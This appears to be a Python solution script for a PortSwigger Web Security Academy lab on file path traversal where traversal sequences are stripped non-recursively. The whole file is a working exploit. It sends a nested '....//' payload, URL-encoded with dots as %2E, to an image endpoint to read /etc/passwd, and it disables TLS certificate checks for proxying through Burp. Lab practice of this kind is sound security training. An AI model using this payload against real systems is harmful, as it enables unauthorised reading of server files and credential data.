# python path_traversal_solution_3.py -t https://0a2b003f035c7287815e203800bd00e9.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class PathTraversalExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def exploit(self):
        payload = '....//....//....//....//....//....//etc/passwd'
        url_encode_payload = urllib.parse.quote(payload, safe='').replace('.', '%2E')
        url = self.url + f'/image?filename={url_encode_payload}'
        print(f"[-] Debug {url}")
        res = self.session.get(url)
        return res.text

def main():
    parser = argparse.ArgumentParser(description="Lab: File path traversal, traversal sequences stripped non-recursively")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = PathTraversalExploit(args.target, args.proxy)

    results = exploit_bot.exploit()
    print(f"\n[*] Results exploit")
    print(results)

if __name__ == "__main__":
    main()